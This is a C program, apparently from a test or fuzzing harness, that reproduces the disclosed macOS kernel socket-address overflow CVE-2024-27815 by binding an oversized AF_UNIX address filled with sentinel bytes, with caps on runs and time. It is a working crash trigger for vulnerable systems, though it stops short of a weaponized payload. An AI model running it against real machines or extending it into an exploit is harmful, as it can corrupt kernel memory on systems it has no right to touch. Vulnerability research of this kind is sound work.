#define _DARWIN_C_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <getopt.h>
#include <inttypes.h>
#include <stddef.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/un.h>
#include <time.h>
#include <unistd.h>

/* Publicly disclosed AF_UNIX datagram path for CVE-2024-27815.
 * Keep this separate from the general fuzzer: the published reproduction was
 * verified on x86_64 Sonoma 14.2-14.4, not on every macOS architecture.
 * The last 31 transmitted bytes use the public demonstrator's sentinel
 * pattern, rather than a guessed address or a weaponized follow-on step. */
#define KNOWN_ID "CVE-2024-27815"
#define ADDRESS_LENGTH 255U
#define SENTINEL_OFFSET 224U
#define MAX_ITERATIONS 16U
#define MAX_DURATION 60U

typedef union {
    struct sockaddr_un address;
    uint8_t bytes[ADDRESS_LENGTH + 1U];
} address_buffer_t;

_Static_assert(sizeof(address_buffer_t) >= ADDRESS_LENGTH + 1U,
               "address buffer is too small");

static uint64_t now_ms(void) {
    struct timespec now;
    clock_gettime(CLOCK_MONOTONIC, &now);
    return (uint64_t)now.tv_sec * 1000U + (uint64_t)now.tv_nsec / 1000000U;
}

static bool parse_u64(const char *text, uint64_t *out) {
    if (!text || !*text || *text == '-') return false;
    errno = 0;
    char *end = NULL;
    unsigned long long value = strtoull(text, &end, 10);
    if (errno || *end) return false;
    *out = (uint64_t)value;
    return true;
}

static bool make_dir(const char *path) {
    char copy[1200];
    size_t length = strlen(path);
    if (!length || length >= sizeof(copy)) return false;
    memcpy(copy, path, length + 1);
    for (char *p = copy + 1; *p; p++) {
        if (*p != '/') continue;
        *p = 0;
        if (mkdir(copy, 0700) && errno != EEXIST) return false;
        *p = '/';
    }
    if (mkdir(copy, 0700) && errno != EEXIST) return false;
    struct stat st;
    return stat(path, &st) == 0 && S_ISDIR(st.st_mode);
}

static bool create_file(const char *path, const void *bytes, size_t length) {
    int fd = open(path, O_WRONLY | O_CREAT | O_EXCL, 0600);
    if (fd < 0) return false;
    const uint8_t *cursor = bytes;
    bool ok = true;
    while (length) {
        ssize_t count = write(fd, cursor, length);
        if (count < 0 && errno == EINTR) continue;
        if (count <= 0) { ok = false; break; }
        cursor += count;
        length -= (size_t)count;
    }
    if (ok) ok = fsync(fd) == 0;
    if (close(fd)) ok = false;
    return ok;
}

static bool sync_directory(const char *path) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return false;
    bool ok = fsync(fd) == 0;
    if (close(fd)) ok = false;
    return ok;
}

static bool prepare_address(address_buffer_t *buffer, char *path, size_t cap) {
    memset(buffer, 0, sizeof(*buffer));
    int length = snprintf(path, cap, "/tmp/odyssey-27815-%ld.sock", (long)getpid());
    if (length < 0 || (size_t)length >= cap ||
        (size_t)length >= sizeof(buffer->address.sun_path)) return false;
    buffer->address.sun_len = ADDRESS_LENGTH;
    buffer->address.sun_family = AF_UNSPEC;
    memcpy(buffer->address.sun_path, path, (size_t)length + 1U);
    /* Bytes 224..254 mirror the published 31-byte demonstration. The 256th
       byte remains available in userspace, matching the source buffer size. */
    memset(buffer->bytes + SENTINEL_OFFSET, 0x40, 8);
    memset(buffer->bytes + SENTINEL_OFFSET + 8, 0x41, 8);
    memset(buffer->bytes + SENTINEL_OFFSET + 16, 0x42, 8);
    memset(buffer->bytes + SENTINEL_OFFSET + 24, 0x43, 4);
    memset(buffer->bytes + SENTINEL_OFFSET + 28, 0x44, 2);
    buffer->bytes[SENTINEL_OFFSET + 30] = 0x45;
    return true;
}

static void usage(FILE *out) {
    fprintf(out, "Usage: known-27815 [--duration SEC] [--iterations N] "
        "[--workdir DIR]\n"
        "       known-27815 --selftest\n"
        "Bounded disclosed-path probe; no CVE match is inferred from a return value.\n");
}

int main(int argc, char **argv) {
    address_buffer_t address;
    char socket_path[sizeof(address.address.sun_path)];
    if (!prepare_address(&address, socket_path, sizeof(socket_path))) return 1;
    if (argc == 2 && !strcmp(argv[1], "--selftest")) {
        if (address.address.sun_len != ADDRESS_LENGTH ||
            address.address.sun_family != AF_UNSPEC ||
            address.bytes[SENTINEL_OFFSET] != 0x40 ||
            address.bytes[SENTINEL_OFFSET + 30] != 0x45 ||
            address.bytes[ADDRESS_LENGTH] != 0 ||
            strcmp(address.address.sun_path, socket_path)) return 1;
        puts("known-27815 selftest passed");
        return 0;
    }

    const char *workdir = "runs/known/CVE-2024-27815";
    uint64_t duration = 5, iterations = 1;
    static const struct option options[] = {
        {"duration", required_argument, NULL, 'd'},
        {"iterations", required_argument, NULL, 'i'},
        {"workdir", required_argument, NULL, 'w'},
        {"help", no_argument, NULL, 'h'},
        {NULL, 0, NULL, 0}
    };
    int opt;
    while ((opt = getopt_long(argc, argv, "", options, NULL)) != -1) {
        uint64_t value;
        if (opt == 'h') { usage(stdout); return 0; }
        if (opt == 'w') { workdir = optarg; continue; }
        if (!parse_u64(optarg, &value)) { usage(stderr); return 2; }
        if (opt == 'd') duration = value;
        else if (opt == 'i') iterations = value;
        else { usage(stderr); return 2; }
    }
    if (optind != argc || duration < 1 || duration > MAX_DURATION ||
        iterations < 1 || iterations > MAX_ITERATIONS || strlen(workdir) > 1000) {
        usage(stderr);
        return 2;
    }
    if (!make_dir(workdir)) { perror("workdir"); return 1; }
    char input_path[1200], marker_path[1200];
    int input_length = snprintf(input_path, sizeof(input_path), "%s/input.bin", workdir);
    int marker_length = snprintf(marker_path, sizeof(marker_path), "%s/run-start", workdir);
    if (input_length < 0 || marker_length < 0 ||
        (size_t)input_length >= sizeof(input_path) ||
        (size_t)marker_length >= sizeof(marker_path)) return 1;
    char marker[1024];
    int text_length = snprintf(marker, sizeof(marker),
        "class=UnixSocketPublicAPI\nname=AF_UNIX-datagram\ntype=0\n"
        "known_issue_id=" KNOWN_ID "\n"
        "duration=%" PRIu64 "\niterations=%" PRIu64 "\nstarted=%lld\n",
        duration, iterations, (long long)time(NULL));
    if (text_length < 0 || (size_t)text_length >= sizeof(marker) ||
        !create_file(input_path, address.bytes, ADDRESS_LENGTH) ||
        !create_file(marker_path, marker, (size_t)text_length) ||
        !sync_directory(workdir)) {
        fprintf(stderr, "could not preserve known-path input and run marker\n");
        return 1;
    }

    uint64_t deadline = now_ms() + duration * UINT64_C(1000);
    uint64_t attempts = 0, bound = 0, zero_writes = 0;
    int last_bind_errno = 0, last_write_errno = 0;
    int status = 0;
    while (attempts < iterations && now_ms() < deadline) {
        struct stat prior;
        if (lstat(socket_path, &prior) == 0 || errno != ENOENT) {
            fprintf(stderr, "socket path already exists; refusing to replace it\n");
            status = 1;
            break;
        }
        int sockets[2] = {-1, -1};
        if (socketpair(PF_LOCAL, SOCK_DGRAM, 0, sockets)) {
            perror("socketpair"); status = 1; break;
        }
        attempts++;
        if (bind(sockets[1], (const struct sockaddr *)address.bytes, ADDRESS_LENGTH) == 0) {
            bound++;
            if (write(sockets[1], "", 0) == 0) zero_writes++;
            else { last_write_errno = errno; status = 1; }
            if (unlink(socket_path)) { perror("unlink"); status = 1; }
        } else {
            last_bind_errno = errno;
            /* A rejected address did not reach the published path, so the
               runner must not report this as a completed negative test. */
            close(sockets[0]); close(sockets[1]);
            status = 1;
            break;
        }
        if (close(sockets[0])) status = 1;
        if (close(sockets[1])) status = 1;
        if (status) break;
    }
    printf("known_issue=%s attempts=%" PRIu64 " bound=%" PRIu64
           " zero_writes=%" PRIu64 " bind_errno=%d write_errno=%d\n",
           KNOWN_ID, attempts, bound, zero_writes,
           last_bind_errno, last_write_errno);
    return status;
}
